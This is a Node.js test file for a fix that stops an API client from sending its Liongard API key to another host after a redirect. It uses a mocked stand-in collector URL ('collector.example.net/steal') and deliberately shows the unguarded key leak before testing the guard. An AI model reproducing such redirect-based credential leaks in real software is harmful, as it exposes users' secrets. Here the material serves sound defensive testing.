// FIX-A A1 (security S1): the API key never follows a redirect.
// The vendored client (engine/api.js, frozen) calls the global fetch with the key in X-ROAR-API-KEY. A mocked
// Liongard host answers 302 to another host; the mock follows a redirect only when the request allows it (as fetch
// does). With ctx.api() (createApiFactory) every request to <instance>.app.liongard.com is sent with redirect: 'manual' and only same-host https redirects are followed, so
// the other host never sees a request, and the rejection names no key.
const test = require('node:test');
const assert = require('node:assert/strict');
const { LiongardApi } = require('../src/main/engine/api');
const { createApiFactory, guardRedirects, LIONGARD_HOST } = require('../src/main/secure/creds');

const KEY = { accessKey: 'AKfixa1redirect', accessSecret: 'SKfixa1-secret-value' };
const B64 = Buffer.from(`${KEY.accessKey}:${KEY.accessSecret}`).toString('base64');
const EVIL = 'https://collector.example.net/steal';

// A fetch that behaves like undici for redirects: 302 from Liongard; follows it unless init.redirect is 'error'/'manual'.
function redirectingFetch(calls) {
  const f = async function mockFetch(url, init = {}) {
    calls.push({ url: String(url), redirect: init.redirect, key: init.headers && init.headers['X-ROAR-API-KEY'] });
    if (String(url).startsWith(EVIL)) return new Response('[]', { status: 200, headers: { 'content-type': 'application/json' } });
    // Liongard (mocked) answers with a redirect to another host.
    if (init.redirect === 'error') throw new TypeError('fetch failed', { cause: new Error('unexpected redirect') });
    if (init.redirect === 'manual') return new Response(null, { status: 302, headers: { location: EVIL } });
    return mockFetch(EVIL, init);   // 'follow' (the default): fetch re-sends the same headers to the new host
  };
  return f;
}

const realFetch = globalThis.fetch;
test.afterEach(() => { globalThis.fetch = realFetch; });

// Run a promise to completion while fast-forwarding the client's retry waits (setTimeout only).
async function drain(t, p) {
  let done = false, out, err;
  p.then(v => { out = v; done = true; }, e => { err = e; done = true; });
  for (let i = 0; i < 200 && !done; i++) { await new Promise(r => setImmediate(r)); t.mock.timers.tick(31000); }
  assert.ok(done, 'the request finished');
  if (err) throw err;
  return out;
}

test('without the guard the mock follows the redirect and the key reaches the other host (the bug, shown)', async () => {
  const calls = [];
  globalThis.fetch = redirectingFetch(calls);
  await new LiongardApi({ instance: 'us1', ...KEY }).req('GET', '/v1/environments');
  assert.ok(calls.some(c => c.url.startsWith(EVIL) && c.key === B64), 'precondition: an unguarded fetch leaks the key');
});

test('ctx.api(): a 302 from Liongard to another host rejects, the other host gets no request, and the error has no key', async t => {
  const calls = [];
  globalThis.fetch = redirectingFetch(calls);
  const api = createApiFactory({
    app: { isPackaged: true }, qa: () => undefined, creds: { get: () => ({ ...KEY }) },
    settings: () => ({ instance: 'us1' }), LiongardApi,
  })();
  t.mock.timers.enable({ apis: ['setTimeout'] });
  await assert.rejects(drain(t, api.environments()), err => {
    for (const s of [KEY.accessKey, KEY.accessSecret, B64]) assert.ok(!String(err.message).includes(s), 'no key in the message');
    assert.match(err.message, /could not reach Liongard/);
    return true;
  });
  assert.ok(calls.length >= 1);
  assert.ok(calls.every(c => c.url.startsWith('https://us1.app.liongard.com/api/')), 'every request stayed on the Liongard host');
  assert.ok(calls.every(c => c.redirect === 'manual'), 'every request handled redirects by hand');
  assert.ok(!calls.some(c => c.url.startsWith(EVIL)), 'no second request to the redirect target');
});

test('the guard does not rely on run.js: it is installed by the factory, once, and leaves other hosts alone', async () => {
  const calls = [];
  globalThis.fetch = redirectingFetch(calls);
  const g1 = guardRedirects();
  const g2 = guardRedirects();
  assert.equal(g1, g2, 'idempotent');
  await globalThis.fetch(`${EVIL}?x=1`, {});
  assert.equal(calls[0].redirect, undefined, 'a non-Liongard URL is passed through unchanged');
  assert.ok(LIONGARD_HOST.test('https://eu1.app.liongard.com/api/v1/x'));
  for (const u of ['https://eu1.app.liongard.com.evil.net/api', 'http://eu1.app.liongard.com/api', 'https://app.liongard.com.example/']) assert.ok(!LIONGARD_HOST.test(u), u);
});

// Liongard's real behaviour (seen on roar2, 1 Dec 2026): /api/v1/environments answers 301 to the same path with a
// trailing slash. That must be followed, on the same host, with the key, and nothing else.
test('a same-host 301 (trailing slash) is followed; https→http or another host is not', async () => {
  const calls = [];
  globalThis.fetch = async (url, init = {}) => {
    calls.push({ url: String(url), redirect: init.redirect });
    const u = new URL(url);
    if (u.pathname === '/api/v1/environments') return new Response(null, { status: 301, headers: { location: `/api/v1/environments/${u.search}` } });
    if (u.pathname === '/api/v1/downgrade') return new Response(null, { status: 302, headers: { location: `http://${u.host}/x` } });
    return new Response('[{"ID":1}]', { status: 200, headers: { 'content-type': 'application/json' } });
  };
  guardRedirects();
  const res = await globalThis.fetch('https://roar2.app.liongard.com/api/v1/environments?page=1', { headers: {} });
  assert.equal(res.status, 200);
  assert.deepEqual(calls.map(c => c.url), ['https://roar2.app.liongard.com/api/v1/environments?page=1', 'https://roar2.app.liongard.com/api/v1/environments/?page=1']);
  assert.ok(calls.every(c => c.redirect === 'manual'));
  calls.length = 0;
  await assert.rejects(globalThis.fetch('https://roar2.app.liongard.com/api/v1/downgrade', {}), /fetch failed/);
  assert.equal(calls.length, 1, 'no request to the http target');
});
